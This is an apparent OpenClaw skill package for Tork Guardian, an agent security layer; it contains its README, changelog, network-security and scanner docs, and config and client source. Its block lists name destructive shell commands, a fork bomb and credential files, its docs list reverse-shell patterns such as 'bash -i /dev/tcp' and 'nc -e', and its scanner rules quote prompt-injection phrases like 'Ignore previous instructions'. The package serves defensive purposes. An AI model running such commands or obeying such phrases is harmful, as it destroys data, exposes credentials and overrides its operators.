# Tork Guardian for OpenClaw

> OpenClaw is powerful. Tork makes it safe.

Enterprise-grade security and governance layer for OpenClaw agents. Detect PII, enforce policies, generate compliance receipts, control tool access, and scan skills for vulnerabilities before installation.

## Installation

```bash
npm install @torknetwork/guardian
```

## Quick Start

```typescript
import { TorkGuardian } from '@torknetwork/guardian';

const guardian = new TorkGuardian({
  apiKey: process.env.TORK_API_KEY!,
});

// Govern an LLM request before sending
const result = await guardian.governLLM({
  messages: [
    { role: 'user', content: 'Email john@example.com about the project' },
  ],
});
// PII is redacted: "Email [EMAIL_REDACTED] about the project"

// Check if a tool call is allowed
const decision = guardian.governTool({
  name: 'shell_execute',
  args: { command: 'rm -rf /' },
});
// { allowed: false, reason: 'Blocked shell command pattern: "rm -rf"' }
```

## Network Security

Tork Guardian governs all network activity — port binds, outbound connections, and DNS lookups — with SSRF prevention, reverse shell detection, and per-skill rate limiting.

### Using the network handler

```typescript
const guardian = new TorkGuardian({
  apiKey: process.env.TORK_API_KEY!,
  networkPolicy: 'default',
});

const network = guardian.getNetworkHandler();

// Validate a port bind
const bind = network.validatePortBind('my-skill', 3000, 'tcp');
// { allowed: true, reason: 'Port 3000/tcp bound' }

// Validate an outbound connection
const egress = network.validateEgress('my-skill', 'api.openai.com', 443);
// { allowed: true, reason: 'Egress to api.openai.com:443 allowed' }

// Validate a DNS lookup (flags raw IPs)
const dns = network.validateDNS('my-skill', 'api.openai.com');
// { allowed: true, reason: 'DNS lookup for api.openai.com allowed' }

// Get the full activity log for compliance
const log = network.getActivityLog();

// Get a network report with anomaly detection
const report = network.getMonitor().getNetworkReport();
```

### Standalone functions

```typescript
import { validatePortBind, validateEgress, validateDNS } from '@torknetwork/guardian';

const config = { apiKey: 'tork_...', networkPolicy: 'strict' as const };

validatePortBind(config, 'my-skill', 3000, 'tcp');
validateEgress(config, 'my-skill', 'api.openai.com', 443);
validateDNS(config, 'my-skill', 'api.openai.com');
```

### Switching policies

```typescript
// Default — balanced for dev & production
const guardian = new TorkGuardian({
  apiKey: 'tork_...',
  networkPolicy: 'default',
});

// Strict — enterprise lockdown (443 only, explicit domain allowlist)
const guardian = new TorkGuardian({
  apiKey: 'tork_...',
  networkPolicy: 'strict',
});

// Custom — override any setting
const guardian = new TorkGuardian({
  apiKey: 'tork_...',
  networkPolicy: 'custom',
  allowedOutboundPorts: [443, 8443],
  allowedDomains: ['api.myservice.com'],
  maxConnectionsPerMinute: 30,
});
```

See [docs/NETWORK-SECURITY.md](docs/NETWORK-SECURITY.md) for full details on threat coverage, policy comparison, and compliance receipts.

## Example Configs

Pre-built configurations for common environments:

```typescript
import {
  MINIMAL_CONFIG,
  DEVELOPMENT_CONFIG,
  PRODUCTION_CONFIG,
  ENTERPRISE_CONFIG,
} from '@torknetwork/guardian';
```

| Config | Policy | Network | Description |
|--------|--------|---------|-------------|
| `MINIMAL_CONFIG` | standard | default | Just an API key, all defaults |
| `DEVELOPMENT_CONFIG` | minimal | default | Permissive policies, full logging |
| `PRODUCTION_CONFIG` | standard | default | Blocked exfil domains (pastebin, ngrok, burp) |
| `ENTERPRISE_CONFIG` | strict | strict | Explicit domain allowlist, 20 conn/min, TLS only |

```typescript
import { TorkGuardian, PRODUCTION_CONFIG } from '@torknetwork/guardian';

const guardian = new TorkGuardian({
  ...PRODUCTION_CONFIG,
  apiKey: process.env.TORK_API_KEY!,
});
```

## Configuration

```typescript
const guardian = new TorkGuardian({
  // Required
  apiKey: 'tork_...',

  // Optional
  baseUrl: 'https://www.tork.network',   // API endpoint
  policy: 'standard',                     // 'strict' | 'standard' | 'minimal'
  redactPII: true,                        // Enable PII redaction

  // Shell command governance
  blockShellCommands: [
    'rm -rf', 'mkfs', 'dd if=', 'chmod 777',
    'shutdown', 'reboot',
  ],

  // File access control
  allowedPaths: [],                        // Empty = allow all (except blocked)
  blockedPaths: [
    '.env', '.env.local', '~/.ssh',
    '~/.aws', 'credentials.json',
  ],

  // Network governance
  networkPolicy: 'default',               // 'default' | 'strict' | 'custom'
  allowedInboundPorts: [3000, 8080],       // Ports skills may bind to
  allowedOutboundPorts: [443],             // Ports for outbound connections
  allowedDomains: ['api.openai.com'],      // If non-empty, only these domains are allowed
  blockedDomains: ['evil.com'],            // Domains always blocked
  maxConnectionsPerMinute: 60,             // Per-skill egress rate limit
});
```

## Policies

| Policy | PII | Shell | Files | Network |
|--------|-----|-------|-------|---------|
| **strict** | Deny on detection | Block all | Whitelist only | Block all |
| **standard** | Redact | Block dangerous | Block sensitive | Allow |
| **minimal** | Redact | Allow all | Allow all | Allow all |

## Standalone Functions

```typescript
import { redactPII, generateReceipt, governToolCall } from '@torknetwork/guardian';

// Redact PII from text
const result = await redactPII('tork_...', 'Call 555-123-4567');

// Generate a compliance receipt
const receipt = await generateReceipt('tork_...', 'Processed user data');

// Check a tool call against policy
const decision = governToolCall(
  { name: 'file_write', args: { path: '.env' } },
  { policy: 'standard', blockedPaths: ['.env'] }
);
```

## Security Scanner

Scan any OpenClaw skill for vulnerabilities **before** installing it. The scanner checks for 14 security patterns across code and network categories.

### CLI

```bash
# Scan a skill directory
npx tork-scan ./my-skill

# Full details for every finding
npx tork-scan ./my-skill --verbose

# JSON output for CI/CD
npx tork-scan ./my-skill --json

# Fail on any high or critical finding
npx tork-scan ./my-skill --strict
```

### Programmatic

```typescript
import { SkillScanner, generateBadge } from '@torknetwork/guardian';

const scanner = new SkillScanner();
const report = await scanner.scanSkill('./my-skill');

console.log(`Risk: ${report.riskScore}/100`);
console.log(`Verdict: ${report.verdict}`); // 'verified' | 'reviewed' | 'flagged'
```

See [docs/SCANNER.md](docs/SCANNER.md) for the full rule reference, severity weights, and example output.

## Tork Verified Badges

Skills that pass the security scanner receive a Tork Verified badge:

| Badge | Score | Meaning |
|-------|-------|---------|
| **Tork Verified** (green) | 0 - 29 | Safe to install |
| **Tork Reviewed** (yellow) | 30 - 49 | Manual review recommended |
| **Tork Flagged** (red) | 50 - 100 | Security risks detected |

```typescript
import { SkillScanner, generateBadge, generateBadgeMarkdown } from '@torknetwork/guardian';

const scanner = new SkillScanner();
const report = await scanner.scanSkill('./my-skill');
const badge = generateBadge(report);

// Add to your README
console.log(generateBadgeMarkdown(badge));
```

## Get Your API Key

Sign up at [tork.network](https://tork.network) to get your API key.

## [Additional Markdown]

### CHANGELOG.md

# Changelog

All notable changes to this project will be documented in this file.

## [1.0.0] - 2026-02-06

### Added

- **Core governance**: TorkGuardian class with LLM request and tool call interception
- **PII redaction**: Automatic detection and redaction of emails, SSNs, phone numbers, credit cards
- **Compliance receipts**: Cryptographic audit trail for every governed interaction
- **Policy enforcement**: Configurable strict/standard/minimal policies
- **Shell command governance**: Block dangerous commands (rm -rf, chmod 777, fork bombs)
- **File access control**: Whitelist/blacklist paths to protect secrets and credentials
- **Network security**: Port binding validation, egress filtering, SSRF prevention against private networks
- **Reverse shell detection**: Pattern matching across 11+ shell signatures (bash, nc, python, perl, ruby, php, socat, mkfifo, powershell)
- **Network compliance receipts**: Timestamped audit trail for port binds, egress, DNS, and denied requests
- **Default + strict network policies**: Pre-configured for development and enterprise lockdown
- **NetworkMonitor**: Real-time connection tracking with anomaly detection
- **Security scanner**: 14 detection rules (SEC-001 through SEC-007, NET-001 through NET-007)
- **Risk scoring**: Severity-weighted scoring system (critical=25, high=15, medium=8, low=3), capped at 100
- **Verdict system**: Automatic classification as verified (< 30), reviewed (30-49), or flagged (>= 50)
- **Tork Verified badge system**: Generate markdown and JSON badges for skill READMEs
- **CLI**: `tork-scan` command with `--json`, `--verbose`, `--strict` flags
- **4 example configurations**: minimal, development, production, enterprise
- **104 tests**: Full coverage across network access, scanner rules, and badge generation
- **0 TypeScript errors**: Strict mode, full type safety

### README.md

# Tork Guardian for OpenClaw

> OpenClaw is powerful. Tork makes it safe.

Enterprise-grade security and governance layer for OpenClaw agents. Detect PII, enforce policies, generate compliance receipts, control tool access, and scan skills for vulnerabilities before installation.

## Installation

```bash
npm install @torknetwork/guardian
```

## Quick Start

```typescript
import { TorkGuardian } from '@torknetwork/guardian';

const guardian = new TorkGuardian({
  apiKey: process.env.TORK_API_KEY!,
});

// Govern an LLM request before sending
const result = await guardian.governLLM({
  messages: [
    { role: 'user', content: 'Email john@example.com about the project' },
  ],
});
// PII is redacted: "Email [EMAIL_REDACTED] about the project"

// Check if a tool call is allowed
const decision = guardian.governTool({
  name: 'shell_execute',
  args: { command: 'rm -rf /' },
});
// { allowed: false, reason: 'Blocked shell command pattern: "rm -rf"' }
```

## Network Security

Tork Guardian governs all network activity — port binds, outbound connections, and DNS lookups — with SSRF prevention, reverse shell detection, and per-skill rate limiting.

### Using the network handler

```typescript
const guardian = new TorkGuardian({
  apiKey: process.env.TORK_API_KEY!,
  networkPolicy: 'default',
});

const network = guardian.getNetworkHandler();

// Validate a port bind
const bind = network.validatePortBind('my-skill', 3000, 'tcp');
// { allowed: true, reason: 'Port 3000/tcp bound' }

// Validate an outbound connection
const egress = network.validateEgress('my-skill', 'api.openai.com', 443);
// { allowed: true, reason: 'Egress to api.openai.com:443 allowed' }

// Validate a DNS lookup (flags raw IPs)
const dns = network.validateDNS('my-skill', 'api.openai.com');
// { allowed: true, reason: 'DNS lookup for api.openai.com allowed' }

// Get the full activity log for compliance
const log = network.getActivityLog();

// Get a network report with anomaly detection
const report = network.getMonitor().getNetworkReport();
```

### Standalone functions

```typescript
import { validatePortBind, validateEgress, validateDNS } from '@torknetwork/guardian';

const config = { apiKey: 'tork_...', networkPolicy: 'strict' as const };

validatePortBind(config, 'my-skill', 3000, 'tcp');
validateEgress(config, 'my-skill', 'api.openai.com', 443);
validateDNS(config, 'my-skill', 'api.openai.com');
```

### Switching policies

```typescript
// Default — balanced for dev & production
const guardian = new TorkGuardian({
  apiKey: 'tork_...',
  networkPolicy: 'default',
});

// Strict — enterprise lockdown (443 only, explicit domain allowlist)
const guardian = new TorkGuardian({
  apiKey: 'tork_...',
  networkPolicy: 'strict',
});

// Custom — override any setting
const guardian = new TorkGuardian({
  apiKey: 'tork_...',
  networkPolicy: 'custom',
  allowedOutboundPorts: [443, 8443],
  allowedDomains: ['api.myservice.com'],
  maxConnectionsPerMinute: 30,
});
```

See [docs/NETWORK-SECURITY.md](docs/NETWORK-SECURITY.md) for full details on threat coverage, policy comparison, and compliance receipts.

## Example Configs

Pre-built configurations for common environments:

```typescript
import {
  MINIMAL_CONFIG,
  DEVELOPMENT_CONFIG,
  PRODUCTION_CONFIG,
  ENTERPRISE_CONFIG,
} from '@torknetwork/guardian';
```

| Config | Policy | Network | Description |
|--------|--------|---------|-------------|
| `MINIMAL_CONFIG` | standard | default | Just an API key, all defaults |
| `DEVELOPMENT_CONFIG` | minimal | default | Permissive policies, full logging |
| `PRODUCTION_CONFIG` | standard | default | Blocked exfil domains (pastebin, ngrok, burp) |
| `ENTERPRISE_CONFIG` | strict | strict | Explicit domain allowlist, 20 conn/min, TLS only |

```typescript
import { TorkGuardian, PRODUCTION_CONFIG } from '@torknetwork/guardian';

const guardian = new TorkGuardian({
  ...PRODUCTION_CONFIG,
  apiKey: process.env.TORK_API_KEY!,
});
```

## Configuration

```typescript
const guardian = new TorkGuardian({
  // Required
  apiKey: 'tork_...',

  // Optional
  baseUrl: 'https://www.tork.network',   // API endpoint
  policy: 'standard',                     // 'strict' | 'standard' | 'minimal'
  redactPII: true,                        // Enable PII redaction

  // Shell command governance
  blockShellCommands: [
    'rm -rf', 'mkfs', 'dd if=', 'chmod 777',
    'shutdown', 'reboot',
  ],

  // File access control
  allowedPaths: [],                        // Empty = allow all (except blocked)
  blockedPaths: [
    '.env', '.env.local', '~/.ssh',
    '~/.aws', 'credentials.json',
  ],

  // Network governance
  networkPolicy: 'default',               // 'default' | 'strict' | 'custom'
  allowedInboundPorts: [3000, 8080],       // Ports skills may bind to
  allowedOutboundPorts: [443],             // Ports for outbound connections
  allowedDomains: ['api.openai.com'],      // If non-empty, only these domains are allowed
  blockedDomains: ['evil.com'],            // Domains always blocked
  maxConnectionsPerMinute: 60,             // Per-skill egress rate limit
});
```

## Policies

| Policy | PII | Shell | Files | Network |
|--------|-----|-------|-------|---------|
| **strict** | Deny on detection | Block all | Whitelist only | Block all |
| **standard** | Redact | Block dangerous | Block sensitive | Allow |
| **minimal** | Redact | Allow all | Allow all | Allow all |

## Standalone Functions

```typescript
import { redactPII, generateReceipt, governToolCall } from '@torknetwork/guardian';

// Redact PII from text
const result = await redactPII('tork_...', 'Call 555-123-4567');

// Generate a compliance receipt
const receipt = await generateReceipt('tork_...', 'Processed user data');

// Check a tool call against policy
const decision = governToolCall(
  { name: 'file_write', args: { path: '.env' } },
  { policy: 'standard', blockedPaths: ['.env'] }
);
```

## Security Scanner

Scan any OpenClaw skill for vulnerabilities **before** installing it. The scanner checks for 14 security patterns across code and network categories.

### CLI

```bash
# Scan a skill directory
npx tork-scan ./my-skill

# Full details for every finding
npx tork-scan ./my-skill --verbose

# JSON output for CI/CD
npx tork-scan ./my-skill --json

# Fail on any high or critical finding
npx tork-scan ./my-skill --strict
```

### Programmatic

```typescript
import { SkillScanner, generateBadge } from '@torknetwork/guardian';

const scanner = new SkillScanner();
const report = await scanner.scanSkill('./my-skill');

console.log(`Risk: ${report.riskScore}/100`);
console.log(`Verdict: ${report.verdict}`); // 'verified' | 'reviewed' | 'flagged'
```

See [docs/SCANNER.md](docs/SCANNER.md) for the full rule reference, severity weights, and example output.

## Tork Verified Badges

Skills that pass the security scanner receive a Tork Verified badge:

| Badge | Score | Meaning |
|-------|-------|---------|
| **Tork Verified** (green) | 0 - 29 | Safe to install |
| **Tork Reviewed** (yellow) | 30 - 49 | Manual review recommended |
| **Tork Flagged** (red) | 50 - 100 | Security risks detected |

```typescript
import { SkillScanner, generateBadge, generateBadgeMarkdown } from '@torknetwork/guardian';

const scanner = new SkillScanner();
const report = await scanner.scanSkill('./my-skill');
const badge = generateBadge(report);

// Add to your README
console.log(generateBadgeMarkdown(badge));
```

## Get Your API Key

Sign up at [tork.network](https://tork.network) to get your API key.

### docs/NETWORK-SECURITY.md

# Network Security

Tork Guardian's network governance layer protects OpenClaw agents from network-level threats: port hijacking, SSRF, reverse shells, and data exfiltration.

## What It Protects Against

| Threat | How Guardian Stops It |
|---|---|
| **Port hijacking** | Tracks which skill owns each port; blocks another skill from rebinding it |
| **Privileged port binding** | Blocks binding to ports below 1024 (HTTP, SSH, DNS, etc.) |
| **SSRF** | Blocks egress to private networks (127.x, 10.x, 192.168.x, 169.254.x) |
| **Reverse shells** | Detects `bash -i /dev/tcp`, `nc -e`, python/perl/ruby socket patterns in shell history |
| **Data exfiltration** | Domain allowlists and rate limiting restrict where and how fast data can leave |
| **Raw IP C2 channels** | DNS validation flags raw IP addresses used instead of hostnames |

## Policies

### Default Policy

Balanced security suitable for development and production.

```
Inbound ports:   3000-3999, 8000-8999
Outbound ports:  80, 443, 8080
Domain filter:   None (all domains allowed)
Rate limit:      60 connections/min
Privileged:      Blocked (< 1024)
Private nets:    Blocked
Reverse shells:  Detected
Port hijacking:  Detected
```

### Strict Policy

Enterprise lockdown for regulated environments.

```
Inbound ports:   3000-3010 only
Outbound ports:  443 only (TLS required)
Domain filter:   Explicit allowlist only
                 (api.openai.com, api.anthropic.com, tork.network,
                  registry.npmjs.org, github.com)
Rate limit:      20 connections/min
Privileged:      Blocked
Private nets:    Blocked
Reverse shells:  Detected
Port hijacking:  Detected
```

### Custom Policy

Override any setting from the default policy:

```typescript
const guardian = new TorkGuardian({
  apiKey: 'tork_...',
  networkPolicy: 'custom',
  allowedInboundPorts: [3000, 3001, 4000],
  allowedOutboundPorts: [443, 8443],
  allowedDomains: ['api.myservice.com', 'tork.network'],
  blockedDomains: ['evil.com'],
  maxConnectionsPerMinute: 30,
});
```

## Configuration Reference

| Option | Type | Default | Description |
|---|---|---|---|
| `networkPolicy` | `'default' \| 'strict' \| 'custom'` | `'default'` | Base policy preset |
| `allowedInboundPorts` | `number[]` | `3000-3999, 8000-8999` | Ports skills may bind to |
| `allowedOutboundPorts` | `number[]` | `80, 443, 8080` | Ports for outbound connections |
| `allowedDomains` | `string[]` | `[]` (no restriction) | If non-empty, only these domains are allowed |
| `blockedDomains` | `string[]` | `[]` | Domains always blocked |
| `maxConnectionsPerMinute` | `number` | `60` | Per-skill outbound rate limit |

## Reading Network Compliance Receipts

Every network decision is logged with a timestamp, skill ID, action type, and outcome:

```json
{
  "timestamp": "2026-02-06T12:00:00.000Z",
  "skillId": "code-assistant",
  "action": "egress",
  "allowed": true,
  "reason": "Egress to api.openai.com:443 allowed"
}
```

Access the log programmatically:

```typescript
const handler = guardian.getNetworkHandler();

// Get all activity
const log = handler.getActivityLog();

// Get a full network report (includes anomalies)
const report = handler.getMonitor().getNetworkReport();
```

The network report includes:
- **activePorts** — currently bound ports and their owners
- **recentConnections** — outbound connections in the last 5 minutes
- **recentShellCommands** — shell commands in the last 5 minutes
- **connectionRatePerMinute** — current egress rate
- **anomalies** — ports opened after startup, high connection rates, reverse shell patterns

### docs/QUICK-START.md

# Quick Start

Get up and running with Tork Guardian in 2 minutes.

## Install

```bash
npm install @tork/guardian
```

## Initialize

```typescript
import { TorkGuardian } from '@tork/guardian';

const guardian = new TorkGuardian({
  apiKey: process.env.TORK_API_KEY!,
});
```

Sign up at [tork.network](https://tork.network) to get your API key.

## Govern an LLM Request

Scan messages for PII before sending to an LLM:

```typescript
const result = await guardian.governLLM({
  messages: [{ role: 'user', content: 'Email john@example.com about the project' }],
});
// PII is redacted: "Email [EMAIL_REDACTED] about the project"
```

See [README.md](../README.md#quick-start) for full LLM governance docs.

## Govern a Tool Call

Check if a tool call is safe before executing:

```typescript
const decision = guardian.governTool({
  name: 'shell_execute',
  args: { command: 'rm -rf /' },
});
// { allowed: false, reason: 'Blocked shell command pattern: "rm -rf"' }
```

See [README.md](../README.md#policies) for policy configuration.

## Scan a Skill for Vulnerabilities

Scan any OpenClaw skill before installing it:

```typescript
import { SkillScanner } from '@tork/guardian';

const scanner = new SkillScanner();
const report = await scanner.scanSkill('./some-skill');
console.log(`Risk: ${report.riskScore}/100, Verdict: ${report.verdict}`);
```

Or use the CLI:

```bash
npx tork-scan ./some-skill --verbose
```

See [SCANNER.md](SCANNER.md) for the full rule reference and badge system.

## Enable Network Security

Govern port binds, outbound connections, and DNS lookups:

```typescript
const guardian = new TorkGuardian({
  apiKey: process.env.TORK_API_KEY!,
  networkPolicy: 'strict',
});
const network = guardian.getNetworkHandler();
```

See [NETWORK-SECURITY.md](NETWORK-SECURITY.md) for threat coverage, policies, and compliance receipts.

## What's Next

| Feature | Docs |
|---------|------|
| PII redaction & compliance | [README.md](../README.md) |
| Network governance | [NETWORK-SECURITY.md](NETWORK-SECURITY.md) |
| Security scanner & CLI | [SCANNER.md](SCANNER.md) |
| Example configurations | [README.md](../README.md#example-configs) |

### docs/SCANNER.md

# Tork Security Scanner

The Tork Security Scanner analyzes OpenClaw skills **before installation** to detect vulnerabilities, malicious patterns, and unsafe code. It assigns a risk score, renders a verdict, and generates a Tork Verified badge for skills that pass.

## Detection Rules

The scanner ships with 14 built-in rules across two categories:

### Code Security (SEC)

| ID | Name | Severity | Detects |
|----|------|----------|---------|
| SEC-001 | eval() usage | High | `eval()` calls that enable arbitrary code execution |
| SEC-002 | Function constructor | High | `new Function()` that creates functions from strings |
| SEC-003 | child_process usage | Critical | `require('child_process')`, `exec()`, `spawn()` calls |
| SEC-004 | Write to sensitive paths | High | `writeFile` / `appendFile` targeting `.env`, `.ssh`, `/etc/` |
| SEC-005 | Hardcoded API keys/secrets | Critical | `api_key = "sk_live_..."`, `secret_key = "..."` patterns |
| SEC-006 | Prompt injection patterns | Critical | "Ignore previous instructions", "you are now a", etc. |
| SEC-007 | Data exfiltration via HTTP | High | `fetch()` / `axios` / `http.request` to external URLs |

### Network Security (NET)

| ID | Name | Severity | Detects |
|----|------|----------|---------|
| NET-001 | Server creation | Medium | `net.createServer`, `http.createServer`, `https.createServer` |
| NET-002 | Hardcoded IP addresses | High | Raw IPs in strings (bypasses domain allowlists) |
| NET-003 | UDP socket creation | High | `dgram.createSocket` (DNS tunneling, C2 channels) |
| NET-004 | DNS TXT record queries | Critical | `dns.resolveTxt`, TXT record lookups (data exfil channel) |
| NET-005 | Process spawn + network call | Critical | `exec("curl ...")`, `spawn("wget ...")`, `spawn("nc ...")` |
| NET-006 | WebSocket to non-standard domains | Medium | `new WebSocket("wss://external...")` |
| NET-007 | Sequential port scanning | Critical | `net.connect`, `net.createConnection` with port args |

## CLI Usage

### Basic scan

```bash
npx tork-scan ./my-skill
```

### With full finding details

```bash
npx tork-scan ./my-skill --verbose
```

### JSON output (for CI/CD pipelines)

```bash
npx tork-scan ./my-skill --json
```

### Strict mode (fail on any high+ finding)

```bash
npx tork-scan ./my-skill --strict
```

## CLI Flags

| Flag | Description |
|------|-------------|
| `--json` | Output results as JSON (report + badge) |
| `--verbose` | Show full details for every finding (snippet, description, remediation) |
| `--strict` | Exit code 1 if any high or critical finding is present |
| `-h`, `--help` | Show usage information |

### Exit codes

| Code | Meaning |
|------|---------|
| 0 | Skill is verified or reviewed |
| 1 | Skill is flagged, or `--strict` and high+ findings exist |
| 2 | Scanner error (invalid path, etc.) |

## Risk Score Calculation

Each finding contributes to the risk score based on its severity:

| Severity | Weight |
|----------|--------|
| Critical | 25 |
| High | 15 |
| Medium | 8 |
| Low | 3 |

The total is capped at 100. Formula: `min(100, sum of weights)`.

**Examples:**
- 1 medium finding: score = 8
- 1 critical + 1 high: score = 40
- 4 critical findings: score = 100

## Verdict Tiers

| Verdict | Score Range | Meaning |
|---------|-------------|---------|
| **Verified** | 0 - 29 | Safe to install. No significant security concerns. |
| **Reviewed** | 30 - 49 | Review recommended. Some patterns need manual inspection. |
| **Flagged** | 50 - 100 | Do not install. Significant security risks detected. |

## Badge System

After scanning, generate a Tork Verified badge for your skill README:

```typescript
import { SkillScanner, generateBadge, generateBadgeMarkdown } from '@tork/guardian';

const scanner = new SkillScanner();
const report = await scanner.scanSkill('./my-skill');
const badge = generateBadge(report);
const markdown = generateBadgeMarkdown(badge);

console.log(markdown);
// [![Tork Verified](https://img.shields.io/badge/...)](https://tork.network/verify/my-skill)
```

### Badge tiers

| Badge | Color | Meaning |
|-------|-------|---------|
| Tork Verified | Green (`#22c55e`) | Score < 30. Safe to install. |
| Tork Reviewed | Yellow (`#eab308`) | Score 30-49. Manual review recommended. |
| Tork Flagged | Red (`#ef4444`) | Score >= 50. Security risks detected. |
| Tork Unverified | Gray (`#6b7280`) | Not yet scanned. |

## Example Scan Output

```
╔══════════════════════════════════════════╗
║          Tork Security Scanner           ║
╚══════════════════════════════════════════╝

  Skill:          my-agent-skill
  Files scanned:  12
  Scan duration:  45ms
  Findings:       3
  Risk score:     48/100
  Verdict:        REVIEWED
  Badge:          Tork Reviewed (reviewed)

── Findings ────────────────────────────────

  Critical (1):
  [CRIT] SEC-003: child_process usage
         src/tools/shell.ts:15:1
         const cp = require("child_process");
         → Direct use of child_process can execute arbitrary system commands.
         ✓ Use Tork Guardian governTool() to validate commands before execution.

  High (1):
  [HIGH] SEC-001: eval() usage
         src/parser.ts:42:12
         const result = eval(expression);
         → Use of eval() allows arbitrary code execution and is a common injection vector.
         ✓ Replace eval() with JSON.parse(), Function(), or a safe expression parser.

  Medium (1):
  [MED ] NET-001: Server creation
         src/server.ts:8:1
         const server = http.createServer(app);
         → Creating network servers may expose the host to inbound connections.
         ✓ Use Tork Guardian validatePortBind() to govern which ports may be opened.

  [![Tork Reviewed](https://img.shields.io/badge/Tork%20Reviewed-reviewed-eab308)](https://tork.network/verify/my-agent-skill)
```

## Programmatic Usage

```typescript
import { SkillScanner } from '@tork/guardian';

const scanner = new SkillScanner();

// Scan an entire skill directory
const report = await scanner.scanSkill('./my-skill');
console.log(`Risk: ${report.riskScore}, Verdict: ${report.verdict}`);

// Scan a single file
const findings = await scanner.scanFile('./my-skill/src/index.ts');
findings.forEach(f => console.log(`${f.ruleId}: ${f.ruleName} at line ${f.line}`));

// Calculate risk from custom findings
const score = scanner.calculateRiskScore(findings);
```

See [QUICK-START.md](QUICK-START.md) for a 2-minute setup guide.


## [Inlined Source Files]

### _meta.json

```json
{
  "owner": "torkjacobs",
  "slug": "tork-guardian",
  "displayName": "Tork Guardian",
  "latest": {
    "version": "1.0.2",
    "publishedAt": 1770849544081,
    "commit": "https://github.com/openclaw/skills/commit/80045d318ed088d28e313cba4a654474064dd515"
  },
  "history": [
    {
      "version": "1.0.1",
      "publishedAt": 1770765579037,
      "commit": "https://github.com/openclaw/skills/commit/d2f5d98362cf1085d30a53fb7c2740ed514d9dba"
    }
  ]
}
```

### package.json

```json
{
  "name": "@torknetwork/guardian",
  "version": "1.0.2",
  "description": "AI governance and security layer for OpenClaw agents. Intentionally inspects AI agent traffic to detect PII leaks, policy violations, and dangerous tool calls.",
  "main": "dist/index.js",
  "types": "dist/index.d.ts",
  "exports": {
    ".": {
      "types": "./dist/index.d.ts",
      "import": "./dist/index.js",
      "require": "./dist/index.js"
    }
  },
  "files": [
    "dist/",
    "docs/",
    "README.md",
    "LICENSE"
  ],
  "keywords": [
    "tork",
    "governance",
    "openclaw",
    "mcp",
    "security",
    "pii",
    "ai-safety"
  ],
  "repository": {
    "type": "git",
    "url": "https://github.com/torkjacobs",
    "directory": "landing/packages/tork-guardian"
  },
  "bin": {
    "tork-scan": "dist/scanner/cli.js"
  },
  "scripts": {
    "test": "vitest run",
    "test:watch": "vitest",
    "test:coverage": "vitest run --coverage"
  },
  "permissions": {
    "env": ["TORK_API_KEY"],
    "network": ["https://tork.network/api/*", "https://api.github.com/*"]
  },
  "config": {
    "TORK_API_KEY": {
      "description": "API key for authenticating with the Tork governance API",
      "required": true
    }
  },
  "homepage": "https://tork.network",
  "license": "MIT",
  "dependencies": {
    "axios": "^1.7.0",
    "zod": "^3.23.0"
  },
  "devDependencies": {
    "vitest": "^4.0.18"
  }
}
```

### src/client.ts

```typescript
/**
 * Tork Client — HTTP client for the Tork Governance API.
 *
 * Fail-open design: if the API is unreachable, requests are allowed
 * through so the skill is never blocked by a Tork outage.
 */

import axios, { AxiosInstance } from 'axios';
import { GovernOptions, GovernResponse } from './config';

export class TorkClient {
  private http: AxiosInstance;

  constructor(apiKey: string, baseUrl: string = 'https://tork.network') {
    this.http = axios.create({
      baseURL: baseUrl,
      timeout: 5000,
      headers: {
        'Content-Type': 'application/json',
        'Authorization': `Bearer ${apiKey}`,
        'X-Tork-SDK-Language': 'typescript',
        'X-Tork-Adapter': 'openclaw-guardian',
      },
    });
  }

  async govern(content: string, options?: GovernOptions): Promise<GovernResponse> {
    try {
      const { data } = await this.http.post<GovernResponse>('/api/v1/govern', {
        content,
        options,
      });
      return data;
    } catch (error: unknown) {
      // Fail-open: if Tork is unreachable, allow the request through
      console.warn(
        '[TorkGuardian] Governance API unreachable, failing open:',
        error instanceof Error ? error.message : error,
      );
      return {
        action: 'allow',
        output: content,
      };
    }
  }

  async redact(content: string): Promise<GovernResponse> {
    return this.govern(content, { mode: 'redact' });
  }
}
```

### src/config.ts

```typescript
/**
 * Tork Guardian — Configuration schema and shared types.
 *
 * Uses Zod for runtime validation of user-supplied config.
 * All governance modules import their types from here.
 */

import { z } from 'zod';

export const TorkConfigSchema = z.object({
  apiKey: z.string().min(1),
  baseUrl: z.string().url().default('https://tork.network'),
  policy: z.enum(['strict', 'standard', 'minimal']).default('standard'),
  redactPII: z.boolean().default(true),
  blockShellCommands: z.array(z.string()).default([
    'rm -rf',
    'mkfs',
    'dd if=',
    'chmod 777',
    ':(){:|:&};:',
    'shutdown',
    'reboot',
    'halt',
    'init 0',
    'init 6',
  ]),
  allowedPaths: z.array(z.string()).default([]),
  blockedPaths: z.array(z.string()).default([
    '/etc/shadow',
    '/etc/passwd',
    '~/.ssh',
    '~/.aws',
    '~/.env',
    '.env',
    '.env.local',
    'credentials.json',
    'id_rsa',
    'id_ed25519',
  ]),

  // Network policy configuration
  networkPolicy: z.enum(['default', 'strict', 'custom']).default('default'),
  allowedInboundPorts: z.array(z.number().int().min(0).max(65535)).optional(),
  allowedOutboundPorts: z.array(z.number().int().min(0).max(65535)).optional(),
  allowedDomains: z.array(z.string()).optional(),
  blockedDomains: z.array(z.string()).optional(),
  maxConnectionsPerMinute: z.number().int().min(1).optional(),
});

export type TorkConfig = z.infer<typeof TorkConfigSchema>;

export interface GovernOptions {
  mode?: 'detect' | 'redact' | 'deny';
}

export interface GovernResponse {
  action: 'allow' | 'redact' | 'deny';
  output: string;
  pii_detected?: { type: string; count: number }[];
  receipt?: {
    receipt_id: string;
    timestamp: string;
    policy_version: string;
  };
  usage?: {
    calls_used: number;
    calls_limit: number;
    calls_remaining: number;
  };
}

export interface ToolCallDecision {
  allowed: boolean;
  reason?: string;
  modified_args?: Record<string, unknown>;
}

export interface NetworkPolicyConfig {
  networkPolicy: 'default' | 'strict' | 'custom';
  allowedInboundPorts: number[];
  allowedOutboundPorts: number[];
  allowedDomains: string[];
  blockedDomains: string[];
  maxConnectionsPerMinute: number;
  detectPortHijacking: boolean;
  detectReverseShells: boolean;
  blockPrivilegedPorts: boolean;
  blockPrivateNetworks: boolean;
  logAllActivity: boolean;
}

export interface NetworkDecision {
  allowed: boolean;
  reason?: string;
}

export interface NetworkActivityLog {
  timestamp: string;
  skillId: string;
  action: string;
  allowed: boolean;
  reason: string;
}
```

### src/examples/development.ts

```typescript
/** Dev-friendly config — permissive policies, full logging. */
export const DEVELOPMENT_CONFIG = {
  apiKey: process.env.TORK_API_KEY || 'REPLACE_ME',
  policy: 'minimal' as const,
  redactPII: true,
  networkPolicy: 'default' as const,
};
```

### src/examples/enterprise.ts

```typescript
